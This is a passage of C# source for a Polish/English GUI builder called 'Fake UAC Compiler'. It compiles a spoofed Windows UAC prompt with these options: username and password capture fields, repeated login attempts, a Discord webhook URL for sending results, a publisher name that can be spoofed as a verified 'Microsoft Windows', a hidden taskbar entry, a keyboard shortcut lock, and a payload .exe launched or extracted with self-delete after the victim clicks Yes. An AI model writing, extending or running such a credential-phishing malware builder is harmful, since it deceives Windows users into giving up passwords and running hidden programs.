                lblStatus.ForeColor = isUiDark ? Color.FromArgb(255, 110, 110) : Color.FromArgb(200, 0, 0);
                lblStatus.Text = ex.Message;
            }
            return false;
        }
    }

    static bool EnsureCscCompiler()
    {
        if (cmbCompilerSource != null && cmbCompilerSource.SelectedIndex == 1)
        {
            CSC = ExtractBuiltInCompiler();
            return true;
        }

        CSC = SYS_CSC;
        if (File.Exists(CSC)) return true;

        if (SUPPRESS_ERROR_DIALOG) return false;

        int choice = 0; // 0=cancel, 1=use built-in, 2=browse manually
        try
        {
            using (Form dlg = new Form())
            {
                dlg.Text = S("Brak kompilatora Microsoft C# (csc.exe)", "Missing Microsoft C# Compiler (csc.exe)");
                dlg.ClientSize = new Size(520, 210);
                dlg.FormBorderStyle = FormBorderStyle.FixedDialog;
                dlg.MaximizeBox = false;
                dlg.MinimizeBox = false;
                dlg.StartPosition = (mainFormRef != null && mainFormRef.Visible)
                    ? FormStartPosition.CenterParent : FormStartPosition.CenterScreen;
                dlg.Font = new Font("Segoe UI", 9);
                dlg.BackColor = Color.White;
                dlg.HandleCreated += delegate(object s, EventArgs ev) { ApplyDwmTitleBar(dlg, isUiDark); };

                Label lbl = new Label();
                lbl.Text = S(
                    "Nie znaleziono systemowego kompilatora C# w domyślnej ścieżce Windows:\r\n" + SYS_CSC + "\r\n\r\n"
                    + "Możesz jednym kliknięciem wypakować i użyć wbudowanego w program kompilatora\r\n"
                    + "(zostanie wypakowany do podfolderu '/kompilator' obok programu) albo wskazać csc.exe ręcznie.",
                    "Windows C# compiler was not found at the default system path:\r\n" + SYS_CSC + "\r\n\r\n"
                    + "You can extract and use the built-in compiler with one click (unpacked to '/kompilator'\r\n"
                    + "beside this program) or browse for csc.exe manually.");
                lbl.Location = new Point(16, 14);
                lbl.Size = new Size(488, 130);
                dlg.Controls.Add(lbl);

                Button btnBuiltIn = new Button();
                btnBuiltIn.Text = S("Użyj wbudowanego kompilatora", "Use built-in compiler");
                btnBuiltIn.Tag = "primary_btn";
                btnBuiltIn.Font = new Font("Segoe UI", 9, FontStyle.Bold);
                btnBuiltIn.Location = new Point(16, 162);
                btnBuiltIn.Size = new Size(218, 32);
                btnBuiltIn.Cursor = Cursors.Hand;
                btnBuiltIn.Click += delegate(object s, EventArgs ev) { choice = 1; dlg.DialogResult = DialogResult.OK; dlg.Close(); };
                dlg.Controls.Add(btnBuiltIn);

                Button btnBrowse = new Button();
                btnBrowse.Text = S("Wskaż ręcznie csc.exe...", "Browse for csc.exe...");
                btnBrowse.Location = new Point(242, 162);
                btnBrowse.Size = new Size(166, 32);
                btnBrowse.Cursor = Cursors.Hand;
                btnBrowse.Click += delegate(object s, EventArgs ev) { choice = 2; dlg.DialogResult = DialogResult.Yes; dlg.Close(); };
                dlg.Controls.Add(btnBrowse);

                Button btnCan = new Button();
                btnCan.Text = S("Anuluj", "Cancel");
                btnCan.Location = new Point(416, 162);
                btnCan.Size = new Size(88, 32);
                btnCan.Cursor = Cursors.Hand;
                btnCan.DialogResult = DialogResult.Cancel;
                dlg.Controls.Add(btnCan);

                dlg.AcceptButton = btnBuiltIn;
                dlg.CancelButton = btnCan;
                ApplyThemeRecursive(dlg, isUiDark);
                dlg.ShowDialog();
            }
        }
        catch { return false; }

        if (choice == 1)
            return SwitchToBuiltInCompiler(false);
        if (choice != 2)
            return false;

        try
        {
            using (OpenFileDialog ofd = new OpenFileDialog())
            {
                ofd.Title = S(
                    "Wskaż kompilator Microsoft csc.exe (.NET Framework v4.0.30319)",
                    "Select Microsoft csc.exe compiler (.NET Framework v4.0.30319)");
                ofd.Filter = S(
                    "Kompilator C# (csc.exe)|csc.exe|Pliki wykonywalne (*.exe)|*.exe",
                    "C# Compiler (csc.exe)|csc.exe|Executables (*.exe)|*.exe");
                ofd.FileName = "csc.exe";
                string localCscDir = Path.Combine(FOLDER ?? "", "Microsoft CSC");
                string parentCscDir = "";
                try
                {
                    DirectoryInfo p = !string.IsNullOrEmpty(FOLDER) ? Directory.GetParent(FOLDER) : null;
                    if (p != null) parentCscDir = Path.Combine(p.FullName, "Microsoft CSC");
                } catch { }
                if (Directory.Exists(localCscDir))
                    ofd.InitialDirectory = localCscDir;
                else if (!string.IsNullOrEmpty(parentCscDir) && Directory.Exists(parentCscDir))
                    ofd.InitialDirectory = parentCscDir;
                else if (!string.IsNullOrEmpty(FOLDER) && Directory.Exists(FOLDER))
                    ofd.InitialDirectory = FOLDER;

                if (ofd.ShowDialog() == DialogResult.OK && File.Exists(ofd.FileName))
                {
                    SYS_CSC = ofd.FileName;
                    CSC = SYS_CSC;
                    return true;
                }
            }
        }
        catch { }
        return false;
    }

    static void ExtractEmbeddedProjectFiles()
    {
        ASSET_DIR = FOLDER;
        try
        {
            Assembly asm = Assembly.GetExecutingAssembly();
            const string prefix = "embedded_asset__";
            List<string> resNames = new List<string>();
            foreach (string r in asm.GetManifestResourceNames())
            {
                if (r.StartsWith(prefix, StringComparison.OrdinalIgnoreCase))
                    resNames.Add(r);
            }
            if (resNames.Count == 0) return;

            foreach (string resName in resNames)
            {
                string fileName = Path.GetFileName(resName.Substring(prefix.Length));
                if (string.IsNullOrEmpty(fileName)) continue;

                string targetPath = Path.Combine(ASSET_DIR, fileName);
                if (OVERWRITE_EMBEDDED_ON_START || !File.Exists(targetPath))
                {
                    try
                    {
                        WriteManifestResourceToFile(asm, resName, targetPath);
                    }
                    catch
                    {
                        // Jeśli folder docelowy jest tylko do odczytu, użyj bezpiecznego folderu w %TEMP%
                        string fallbackDir = Path.Combine(Path.GetTempPath(), "fake_uac_portable");
                        Directory.CreateDirectory(fallbackDir);
                        ASSET_DIR = fallbackDir;
                        string fbTarget = Path.Combine(ASSET_DIR, fileName);
                        if (OVERWRITE_EMBEDDED_ON_START || !File.Exists(fbTarget))
                            WriteManifestResourceToFile(asm, resName, fbTarget);
                    }
                }
            }
        }
        catch { }
    }

    static void WriteManifestResourceToFile(Assembly asm, string resName, string destPath)
    {
        using (Stream s = asm.GetManifestResourceStream(resName))
        {
            if (s == null) return;
            using (FileStream fs = new FileStream(destPath, FileMode.Create, FileAccess.Write))
            {
                byte[] buf = new byte[65536];
                int read;
                while ((read = s.Read(buf, 0, buf.Length)) > 0)
                    fs.Write(buf, 0, read);
            }
        }
    }

    [STAThread]
    static void Main()
    {
        try
        {
            FOLDER = Path.GetDirectoryName(Application.ExecutablePath);
            ExtractEmbeddedProjectFiles();
            SOURCE_CS = Path.Combine(ASSET_DIR, "fake_uac.cs");
            if (!File.Exists(SOURCE_CS)) SOURCE_CS = Path.Combine(FOLDER, "fake_uac.cs");

            Application.EnableVisualStyles();
            Application.SetCompatibleTextRenderingDefault(false);

            Form f = new Form();
            mainFormRef = f;
            f.Text = "Kompilator fake UAC";
            f.ClientSize = new Size(640, 822);
            f.FormBorderStyle = FormBorderStyle.FixedDialog;
            f.MaximizeBox = false;
            f.StartPosition = FormStartPosition.CenterScreen;
            f.Font = new Font("Segoe UI", 9);
            f.BackColor = Color.White;
            f.HandleCreated += delegate(object s, EventArgs ev) { ApplyDwmTitleBar(f, isUiDark); };
            RegText(f, "Kompilator fake UAC", "Fake UAC Compiler");

            // Przycisk Dark / Light mode tuż obok PL/EN
            btnUiDark = new Button();
            btnUiDark.Text = "";
            btnUiDark.Location = new Point(554, 12);
            btnUiDark.Size = new Size(34, 26);
            btnUiDark.FlatStyle = FlatStyle.Flat;
            btnUiDark.Cursor = Cursors.Hand;
            btnUiDark.Paint += delegate(object s, PaintEventArgs pe)
            {
                PaintThemeToggleGlyph(pe.Graphics, btnUiDark.ClientRectangle, isUiDark);
            };
            btnUiDark.Click += delegate(object s, EventArgs ev) { ApplyUiTheme(!isUiDark); };
            try
            {
                ToolTip darkTt = new ToolTip();
                darkTt.SetToolTip(btnUiDark, "Motyw ciemny / jasny (Dark / Light mode)");
            } catch { }
            f.Controls.Add(btnUiDark);

            // Mały kwadratowy przycisk języka PL / EN u góry po prawej (przy krzyżyku okna)
            btnUiLang = new Button();
            btnUiLang.Text = "PL";
            btnUiLang.Location = new Point(594, 12);
            btnUiLang.Size = new Size(36, 26);
            btnUiLang.Font = new Font("Segoe UI", 8.5f, FontStyle.Bold);
            btnUiLang.BackColor = Color.FromArgb(245, 245, 245);
            btnUiLang.ForeColor = Color.FromArgb(40, 40, 40);
            btnUiLang.FlatStyle = FlatStyle.Flat;
            btnUiLang.FlatAppearance.BorderColor = Color.FromArgb(200, 200, 200);
            btnUiLang.FlatAppearance.BorderSize = 1;
            btnUiLang.Cursor = Cursors.Hand;
            btnUiLang.Click += delegate(object s, EventArgs ev)
            {
                ApplyUiLanguage(!isUiEnglish);
            };
            try
            {
                ToolTip langTt = new ToolTip();
                langTt.SetToolTip(btnUiLang, "Język interfejsu / UI language (PL / EN)");
            } catch { }
            f.Controls.Add(btnUiLang);

            // Nagłówek
            Label title = new Label();
            title.Text = "KOMPILATOR fake_uac";
            title.Font = new Font("Segoe UI", 16, FontStyle.Bold);
            title.Location = new Point(15, 12);
            title.AutoSize = true;
            f.Controls.Add(title);
            RegText(title, "KOMPILATOR fake_uac", "fake_uac COMPILER");

            Label info = new Label();
            info.Text = "Ustaw opcje i kliknij SKOMPILUJ. Kompilator weźmie 'fake_uac.cs' z tego folderu,\npodmieni teksty i zbuduje nowy .exe. Oryginał fake_uac.cs nie jest zmieniany.";
            info.Location = new Point(15, 44);
            info.Size = new Size(534, 36);
            info.ForeColor = Color.Gray;
            info.Tag = "muted";
            f.Controls.Add(info);
            RegText(info,
                "Ustaw opcje i kliknij SKOMPILUJ. Kompilator weźmie 'fake_uac.cs' z tego folderu,\npodmieni teksty i zbuduje nowy .exe. Oryginał fake_uac.cs nie jest zmieniany.",
                "Configure options and click COMPILE. The compiler reads 'fake_uac.cs' from this folder,\napplies your settings, and builds a new .exe. The original fake_uac.cs stays untouched.");

            // Zakładki (własne rysowanie zakładek żeby obsługiwały dark mode bez białych ramek)
            ThemedTabControl tabs = new ThemedTabControl();
            tabs.IsDark = delegate() { return isUiDark; };
            mainTabsRef = tabs;
            tabs.Location = new Point(10, 86);
            tabs.Size = new Size(620, 600);
            tabs.Font = new Font("Segoe UI", 9);
            tabs.SizeMode = TabSizeMode.Fixed;
            tabs.ItemSize = new Size(87, 26);

            TabPage tabMain      = new TabPage("Główne");
            TabPage tabSpacing   = new TabPage("Odstępy");
            TabPage tabLocation  = new TabPage("Położenie");
            TabPage tabTextsLook = new TabPage("Teksty/Wygląd");
            TabPage tabCert      = new TabPage("Certyfikat");
            TabPage tabProps     = new TabPage("Właściwości");
            TabPage tabAdv       = new TabPage("Zaawansowane");
            RegText(tabMain,      "Główne",        "Main");
            RegText(tabSpacing,   "Odstępy",       "Spacing");
            RegText(tabLocation,  "Położenie",     "Position");
            RegText(tabTextsLook, "Teksty/Wygląd", "Texts/Look");
            RegText(tabCert,      "Certyfikat",    "Certificate");
            RegText(tabProps,     "Właściwości",   "Properties");
            RegText(tabAdv,       "Zaawansowane",  "Advanced");
            tabMain.BackColor      = Color.White;
            tabSpacing.BackColor   = Color.White;
            tabLocation.BackColor  = Color.White;
            tabTextsLook.BackColor = Color.White;
            tabCert.BackColor      = Color.White;
            tabProps.BackColor     = Color.White;
            tabAdv.BackColor       = Color.White;
            tabs.TabPages.Add(tabMain);
            tabs.TabPages.Add(tabSpacing);
            tabs.TabPages.Add(tabLocation);
            tabs.TabPages.Add(tabTextsLook);
            tabs.TabPages.Add(tabCert);
            tabs.TabPages.Add(tabProps);
            tabs.TabPages.Add(tabAdv);
            f.Controls.Add(tabs);

            BuildMainTab(tabMain);
            BuildSpacingTab(tabSpacing);
            BuildLocationTab(tabLocation);
            BuildTextsAndLookTab(tabTextsLook);
            BuildCertTab(tabCert);
            BuildPropsTab(tabProps);
            BuildAdvancedTab(tabAdv);

            // Pasek profili (Wczytaj / Zapisz konfigurację .uacprofile) oraz przyciski POMOC i SKOMPILUJ
            int profY = 86 + 600 + 6;
            btnLoadProfile = new Button();
            btnLoadProfile.Text = "Wczytaj profil...";
            btnLoadProfile.Location = new Point(10, profY);
            btnLoadProfile.Size = new Size(150, 26);
            btnLoadProfile.Font = new Font("Segoe UI", 9);
            btnLoadProfile.Cursor = Cursors.Hand;
            btnLoadProfile.Click += new EventHandler(OnLoadProfile);
            RegText(btnLoadProfile, "Wczytaj profil...", "Load profile...");
            f.Controls.Add(btnLoadProfile);

            btnSaveProfile = new Button();
            btnSaveProfile.Text = "Zapisz profil...";
            btnSaveProfile.Location = new Point(166, profY);
            btnSaveProfile.Size = new Size(150, 26);
            btnSaveProfile.Font = new Font("Segoe UI", 9);
            btnSaveProfile.Cursor = Cursors.Hand;
            btnSaveProfile.Click += new EventHandler(OnSaveProfile);
            RegText(btnSaveProfile, "Zapisz profil...", "Save profile...");
            f.Controls.Add(btnSaveProfile);

            Label lblProfileHint = new Label();
            lblProfileHint.Text = "Zapis / wczytanie wszystkich zakładek (.uacprofile)";
            lblProfileHint.Location = new Point(324, profY + 5);
            lblProfileHint.Size = new Size(306, 18);
            lblProfileHint.Font = new Font("Segoe UI", 8.5f);
            lblProfileHint.ForeColor = Color.Gray;
            lblProfileHint.Tag = "muted";
            RegText(lblProfileHint,
                "Zapis / wczytanie wszystkich zakładek (.uacprofile)",
                "Save / load all tab settings (.uacprofile)");
            f.Controls.Add(lblProfileHint);

            int btnY = profY + 32;

            btnHelp = new Button();
            btnHelp.Text = "?  POMOC";
            btnHelp.Location = new Point(520, btnY);
            btnHelp.Size = new Size(110, 44);
            btnHelp.Font = new Font("Segoe UI", 10);
            btnHelp.BackColor = Color.FromArgb(230, 230, 230);
            btnHelp.ForeColor = Color.Black;
            btnHelp.FlatStyle = FlatStyle.Flat;
            btnHelp.FlatAppearance.BorderColor = Color.FromArgb(180, 180, 180);
            btnHelp.FlatAppearance.BorderSize = 1;
            btnHelp.Cursor = Cursors.Hand;
            btnHelp.Click += new EventHandler(OnHelp);
            RegText(btnHelp, "?  POMOC", "?  HELP");
            f.Controls.Add(btnHelp);

            btnCompile = new Button();
            btnCompile.Text = "SKOMPILUJ";
            btnCompile.Location = new Point(10, btnY);
            btnCompile.Size = new Size(500, 44);
            btnCompile.Font = new Font("Segoe UI", 12, FontStyle.Bold);
            btnCompile.BackColor = Color.FromArgb(0, 103, 192);
            btnCompile.ForeColor = Color.White;
            btnCompile.FlatStyle = FlatStyle.Flat;
            btnCompile.FlatAppearance.BorderSize = 0;
            btnCompile.Cursor = Cursors.Hand;
            btnCompile.Click += new EventHandler(OnCompile);
            RegText(btnCompile, "SKOMPILUJ", "COMPILE");
            f.Controls.Add(btnCompile);

            // Status
            lblStatus = new Label();
            lblStatus.Text = "Gotowy do kompilacji.";
            lblStatus.Location = new Point(10, btnY + 50);
            lblStatus.Size = new Size(416, 40);
            lblStatus.ForeColor = Color.Gray;
            lblStatus.Tag = "status";
            lblStatus.Font = new Font("Segoe UI", 9);
            lblStatus.Click += delegate(object s, EventArgs ev)
            {
                if (!string.IsNullOrEmpty(lastErrorReport))
                {
                    if (ShowFullErrorDialog(lastErrorSummary, lastErrorReport))
                        OnCompile(btnCompile, EventArgs.Empty);
                }
            };
            uiLangUpdaters.Add(delegate(bool enMode)
            {
                if (lblStatus.Text == "Gotowy do kompilacji." || lblStatus.Text == "Ready to compile.")
                    lblStatus.Text = enMode ? "Ready to compile." : "Gotowy do kompilacji.";
            });
            f.Controls.Add(lblStatus);

            btnRunLastExe = new Button();
            btnRunLastExe.Text = "Uruchom .exe";
            btnRunLastExe.Location = new Point(432, btnY + 52);
            btnRunLastExe.Size = new Size(98, 28);
            btnRunLastExe.Font = new Font("Segoe UI", 8.5f, FontStyle.Bold);
            btnRunLastExe.Enabled = false;
            btnRunLastExe.Cursor = Cursors.Hand;
            btnRunLastExe.Click += delegate(object s, EventArgs ev)
            {
                try
                {
                    if (!string.IsNullOrEmpty(lastCompiledExePath) && File.Exists(lastCompiledExePath))
                        Process.Start(new ProcessStartInfo(lastCompiledExePath) { WorkingDirectory = Path.GetDirectoryName(lastCompiledExePath) });
                } catch { }
            };
            RegText(btnRunLastExe, "Uruchom .exe", "Run .exe");
            f.Controls.Add(btnRunLastExe);

            btnOpenOutFolder = new Button();
            btnOpenOutFolder.Text = "Folder";
            btnOpenOutFolder.Location = new Point(534, btnY + 52);
            btnOpenOutFolder.Size = new Size(96, 28);
            btnOpenOutFolder.Font = new Font("Segoe UI", 8.5f);
            btnOpenOutFolder.Cursor = Cursors.Hand;
            btnOpenOutFolder.Click += delegate(object s, EventArgs ev)
            {
                try
                {
                    string dirToOpen = (!string.IsNullOrEmpty(lastCompiledExePath) && File.Exists(lastCompiledExePath))
                        ? Path.GetDirectoryName(lastCompiledExePath)
                        : FOLDER;
                    if (Directory.Exists(dirToOpen))
                        Process.Start("explorer.exe", dirToOpen);
                } catch { }
            };
            RegText(btnOpenOutFolder, "Folder", "Folder");
            f.Controls.Add(btnOpenOutFolder);

            isUiDark = DetectWindowsDarkTheme();
            ApplyUiTheme(isUiDark);

            Application.Run(f);
        }
        catch (Exception ex)
        {
            // Last-resort — kompilator nie może crashować z komunikatem Windowsa
            try { MessageBox.Show("Nieoczekiwany błąd kompilatora:\n" + ex.Message, "Błąd", MessageBoxButtons.OK, MessageBoxIcon.Error); } catch { }
        }
    }

    // ─── Budowanie zakładki GŁÓWNE ────────────────────────────────────────────
    static void BuildMainTab(TabPage tab)
    {
        // Panel z AutoScroll — żeby przy wielu polach dało się przewinąć listę w dół
        Panel scroll = new Panel();
        scroll.Dock = DockStyle.Fill;
        scroll.AutoScroll = true;
        scroll.BackColor = Color.White;
        tab.Controls.Add(scroll);

        int W = 560;
        // Kontener wewnętrzny — dzięki niemu AutoScroll nigdy nie psuje pozycji przy pokazywaniu/ukrywaniu pól
        Panel content = new Panel();
        content.Location = new Point(0, 0);
        content.Width = W + 24;
        content.BackColor = Color.White;
        scroll.Controls.Add(content);

        int y = 10;

        txtProgName   = AddTextField(content,
            "Nazwa programu (pokaże się w okienku UAC):",
            "fake_uac.exe", W, ref y,
            "Program name (shown in the UAC prompt):");

        chkCustomProgWrap = AddCheck(content,
            "Własne zawijanie wierszy nazwy programu (Enter = nowa linia)",
            false, W, ref y,
            "Custom program name line breaks (Enter = new line)");

        txtProgNameWrap = new TextBox();
        txtProgNameWrap.Multiline = true;
        txtProgNameWrap.AcceptsReturn = true;
        txtProgNameWrap.ScrollBars = ScrollBars.Vertical;
        txtProgNameWrap.WordWrap = false;
        txtProgNameWrap.Location = new Point(16, y);
        txtProgNameWrap.Size = new Size(W - 32, 52);
        txtProgNameWrap.Font = new Font("Segoe UI", 9.5f);
        txtProgNameWrap.BorderStyle = BorderStyle.FixedSingle;
        txtProgNameWrap.Enabled = false;
        content.Controls.Add(txtProgNameWrap);
        y += 60;

        chkCustomProgWrap.CheckedChanged += delegate
        {
            bool on = chkCustomProgWrap.Checked;
            txtProgNameWrap.Enabled = on;
            txtProgName.ReadOnly = on;
            if (on)
            {
                if (string.IsNullOrEmpty(txtProgNameWrap.Text))
                    txtProgNameWrap.Text = txtProgName.Text;
                try { txtProgNameWrap.Focus(); } catch { }
            }
        };

        // ── Typ wydawcy jako dropdown + nazwa wydawcy ──
        cmbPublisherType = AddCombo(content, "Typ wydawcy:",
            new string[] { "Zweryfikowany wydawca (default)", "Wydawca (niezweryfikowany)" },
            0, W, ref y,
            "Publisher type:",
            new string[] { "Verified publisher (default)", "Publisher (unverified)" });
        txtPublisher  = AddTextField(content,
            "Nazwa wydawcy (np. Nieznany, Microsoft Windows):",
            "Nieznany", W, ref y,
            "Publisher name (e.g. Unknown, Microsoft Windows):");

        txtOrigin     = AddTextField(content,
            "Pochodzenie pliku:",
            "Dysk twardy w tym komputerze", W, ref y,
            "File origin:");

        txtDialogIcon = AddFilePicker(content,
            "Ikona w okienku UAC (PNG/JPG/ICO) — puste = brak ikony (jak w prawdziwym UAC):",
            "Obrazki|*.png;*.jpg;*.jpeg;*.ico", W, ref y,
            "Icon inside UAC dialog (PNG/JPG/ICO) — empty = none (like real UAC):");
        txtExeIcon    = AddFilePicker(content,
            "Ikona pliku .exe (ICO / PNG / JPG / z innego .exe) — puste = domyślna:",
            "Ikony, obrazy lub .exe|*.ico;*.png;*.jpg;*.jpeg;*.exe", W, ref y,
            "Output .exe file icon (ICO / PNG / JPG / from .exe) — empty = default:");

        // ── Wybór opcjonalnego programu uruchamianego po kliknięciu Tak ──
        txtPayloadExe = AddFilePicker(content,
            "Odpalany program po kliknięciu Tak (.exe) (opcjonalne):",
            "Programy|*.exe", W, ref y,
            "Program launched after clicking Yes (.exe) (optional):");

        // Lista rozwijana "Zachowanie" — widoczna TYLKO gdy podano ścieżkę powyżej
        pnlPayloadBehavior = new Panel();
        pnlPayloadBehavior.Location = new Point(0, y);
        pnlPayloadBehavior.Size = new Size(W + 24, 60);
        pnlPayloadBehavior.BackColor = Color.White;
        pnlPayloadBehavior.Visible = false;
        content.Controls.Add(pnlPayloadBehavior);
        int pby = 4;
        cmbPayloadBehavior = AddCombo(pnlPayloadBehavior, "Zachowanie:",
            new string[] {
                "Domyślne — klikamy Tak, odpala się program wabika",
                "Wypakuj wabik w tym samym miejscu obok programu (nie uruchamiaj)",
                "Wypakuj wabik w tym samym miejscu obok programu i uruchom",
                "Wypakuj wabik obok i usun oryginalny program"
            }, 0, W, ref pby,
            "Behavior:",
            new string[] {
                "Default — click Yes, program launches",
                "Extract next to program in same folder (do not launch)",
                "Extract next to program in same folder and launch",
                "Extract next to program and self delete"
            });
        cmbExtractNameMode = AddCombo(pnlPayloadBehavior, "Nazwa przy kolizji:",
            new string[] {
                "Sufiks (domyślnie: _wypakowany)",
                "Prefiks (np. wypakowany_)",
                "Własna pełna nazwa pliku"
            }, 0, W, ref pby,
            "Name on collision:",
            new string[] {
                "Suffix (default: _wypakowany)",
                "Prefix (e.g. wypakowany_)",
                "Custom full filename"
            });
        txtExtractNameText = AddTextField(pnlPayloadBehavior,
            "Sufiks / prefiks / własna nazwa (puste = domyślnie):",
            "_wypakowany", W, ref pby,
            "Suffix / prefix / custom filename (empty = default):");
        cmbExtractNameMode.Enabled = false;
        txtExtractNameText.Enabled = false;
        cmbPayloadBehavior.SelectedIndexChanged += delegate
        {
            bool extractMode = (cmbPayloadBehavior.SelectedIndex >= 1);
            cmbExtractNameMode.Enabled = extractMode;
            txtExtractNameText.Enabled = extractMode;
        };
        pnlPayloadBehavior.Size = new Size(W + 24, pby + 4);

        Panel pnlAfterPayload = new Panel();
        pnlAfterPayload.Location = new Point(0, y);
        pnlAfterPayload.Width = W + 24;
        pnlAfterPayload.BackColor = Color.White;
        content.Controls.Add(pnlAfterPayload);
        int pyMain = 0;

        // Checkboxy
        chkHideTaskbar = AddCheck(pnlAfterPayload, "Ukryj program w pasku zadań (nie widać, że chodzi)", true, W, ref pyMain,
            "Hide program from taskbar (silent background)");
        chkConsentOnly = AddCheck(pnlAfterPayload, "Tryb samej zgody (tylko przyciski Tak / Nie — bez pól logowania)", false, W, ref pyMain,
            "Consent-only mode (Yes / No buttons only — no login fields)");
        chkPasswordOnly = AddCheck(pnlAfterPayload, "Pytaj tylko o hasło (bez pola nazwa użytkownika)", false, W, ref pyMain,
            "Ask for password only (no username box)");
        chkConsentOnly.CheckedChanged += delegate(object s, EventArgs ev)
        {
            try
            {
                bool consent = chkConsentOnly.Checked;
                chkPasswordOnly.Enabled = !consent;
                if (numAttempts != null) numAttempts.Enabled = !consent;
            } catch { }
        };
        chkShowDomain = AddCheck(pnlAfterPayload, "Pokaż linię 'Domena:' pod polami (domyślnie tak)", true, W, ref pyMain,
            "Show 'Domain:' line below fields (default on)");
        txtDomainName = AddTextField(pnlAfterPayload, "Nazwa domeny:",
                                        "PREZENTACJA", W, ref pyMain,
                                        "Domain name:");
        txtDiscordWebhook = AddTextField(pnlAfterPayload, "Discord Webhook URL:",
                                        "", W, ref pyMain,
                                        "Discord Webhook URL:");
        chkBlokadaDanych = AddCheck(pnlAfterPayload, "Blokada skrótów klawiszowych", true, W, ref pyMain,
            "Keyboard shortcuts lock");
        chkWrapProgName = AddCheck(pnlAfterPayload, "Zawijaj długie nazwy programu na nowe linie (jak prawdziwy UAC)", true, W, ref pyMain,
            "Wrap long program names onto multiple lines (like real UAC)");
        pyMain += 6;

        // Język — DEFAULT: Polski (indeks 1)
        cmbLang = AddCombo(pnlAfterPayload, "Język okna (teksty i wskaźnik POL/ENG w rogu):",
            new string[] { "Automatyczny (wykryj z systemu)", "Polski", "Angielski (English)" },
            1, W, ref pyMain,
            "UAC window language (labels and POL/ENG corner indicator):",
            new string[] { "Automatic (detect from Windows)", "Polish", "English" });

        // Motyw — DEFAULT: Jasny (indeks 1)
        cmbTheme = AddCombo(pnlAfterPayload, "Motyw okna UAC:",
            new string[] { "Automatyczny (wykryj z systemu)", "Jasny (light)", "Ciemny (dark)" },
            1, W, ref pyMain,
            "UAC window theme:",
            new string[] { "Automatic (detect from Windows)", "Light", "Dark" });

        // Tryb koloru pasa
        cmbTopColor = AddCombo(pnlAfterPayload, "Kolor górnego pasa okna:",
            new string[] {
                "Default — szary (CMD/PowerShell)",
                "Tylko gdy tryb wydawcy jest ustawiony na niezweryfikowany (żółty)",
                "Własny (HEX) — ustaw kolor poniżej"
            }, 0, W, ref pyMain,
            "Top banner color:",
            new string[] {
                "Default — gray (CMD/PowerShell)",
                "Only when publisher mode is set to unverified (yellow)",
                "Custom (HEX) — set color below"
            });

        // Automatyczne ustawienie żółtego paska przy przełączeniu z Zweryfikowanego na Niezweryfikowanego wydawcę
        // (użytkownik może później ręcznie zmienić wybór w cmbTopColor)
        cmbPublisherType.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            try
            {
                if (uiLangSwitching) return;
                if (cmbPublisherType.SelectedIndex == 1 && cmbTopColor != null)
                    cmbTopColor.SelectedIndex = 1;
            } catch { }
        };

        // Panel z polem HEX — widoczny TYLKO gdy wybrano "Własny"
        pnlCustomHex = new Panel();
        pnlCustomHex.Location = new Point(0, pyMain);
        pnlCustomHex.Size = new Size(W + 24, 60);
        pnlCustomHex.BackColor = Color.White;
        pnlCustomHex.Visible = false;    // default: ukryte (bo cmbTopColor=0 default)
        pnlAfterPayload.Controls.Add(pnlCustomHex);
        int hy = 0;
        txtCustomTopHex = AddTextField(pnlCustomHex,
            "Własny kolor pasa (HEX, np. #E7E7E7 lub #FFC107):",
            "#E7E7E7", W, ref hy,
            "Custom banner color (HEX, e.g. #E7E7E7 or #FFC107):");
        pnlCustomHex.Size = new Size(W + 24, hy + 4);

        // Kontrolki poniżej pola HEX w osobnym panelu, żeby brak było pustej luki gdy HEX jest ukryty
        Panel pnlAfterHex = new Panel();
        pnlAfterHex.Location = new Point(0, pyMain);
        pnlAfterHex.Width = W + 24;
        pnlAfterHex.BackColor = Color.White;
        pnlAfterPayload.Controls.Add(pnlAfterHex);

        int ay = 0;
        // Liczba prób logowania
        Label lblAttempts = new Label();
        lblAttempts.Text = "Liczba prób logowania:";
        lblAttempts.Location = new Point(10, ay);
        lblAttempts.AutoSize = true;
        lblAttempts.MaximumSize = new Size(W, 0);
        lblAttempts.Font = new Font("Segoe UI", 9);
        pnlAfterHex.Controls.Add(lblAttempts);
        RegText(lblAttempts, "Liczba prób logowania:", "Number of login attempts:");
        ay += Math.Max(18, lblAttempts.PreferredHeight) + 2;

        numAttempts = new NumericUpDown();
        numAttempts.Minimum = 1;
        numAttempts.Maximum = 10;
        numAttempts.Value = 2;
        numAttempts.Location = new Point(10, ay);
        numAttempts.Size = new Size(W, 26);
        numAttempts.Font = new Font("Segoe UI", 10);
        pnlAfterHex.Controls.Add(WrapBordered(numAttempts, new Padding(5, 3, 2, 2)));
        ay += 34;

        // Nazwa wyjściowa
        txtOutputName = AddTextField(pnlAfterHex, "Nazwa pliku wyjściowego:",
                                        "moj_fake_uac.exe", W, ref ay,
                                        "Output executable filename:");
        ay += 12;
        pnlAfterHex.Height = ay;
        pnlAfterPayload.Height = pnlAfterHex.Bottom;
        content.Height = pnlAfterPayload.Bottom + 10;

        Action relayoutMain = delegate()
        {
            try
            {
                bool showBeh = !string.IsNullOrEmpty(txtPayloadExe.Text.Trim());
                bool showHex = (cmbTopColor.SelectedIndex == 2);
                content.SuspendLayout();
                pnlPayloadBehavior.Visible = showBeh;
                pnlAfterPayload.Top = showBeh ? pnlPayloadBehavior.Bottom : pnlPayloadBehavior.Top;
                pnlCustomHex.Visible = showHex;
                pnlAfterHex.Top = showHex ? pnlCustomHex.Bottom : pnlCustomHex.Top;
                pnlAfterPayload.Height = pnlAfterHex.Bottom;
                content.Height = pnlAfterPayload.Bottom + 10;
                content.ResumeLayout(true);
            } catch { }
        };

        txtPayloadExe.TextChanged += delegate(object s, EventArgs ev) { relayoutMain(); };
        cmbTopColor.SelectedIndexChanged += delegate(object s, EventArgs ev) { relayoutMain(); };
    }

    // ─── Budowanie zakładki ODSTĘPY ────────────────────────────────────────
    //  Pozwala wybrać preset odstępów między elementami w fake_uac:
    //    0 = Custom preset 1 (dawniej Bieżący)
    //    1 = Oryginalny UAC – długi (default)
    //    2 = Oryginalny UAC – krótki
    //    3 = Customowy (użytkownik wpisuje wartości sam)
    //  Kompilator ustawia w fake_uac.cs 9 zmiennych SPC_*.
    static void BuildSpacingTab(TabPage tab)
    {
        Panel scroll = new Panel();
        scroll.Dock = DockStyle.Fill;
        scroll.AutoScroll = true;
        scroll.BackColor = Color.White;
        tab.Controls.Add(scroll);

        int W = 560;
        Panel content = new Panel();
        content.Location = new Point(0, 0);
        content.Width = W + 24;
        content.BackColor = Color.White;
        scroll.Controls.Add(content);

        int y = 10;

        Label info = new Label();
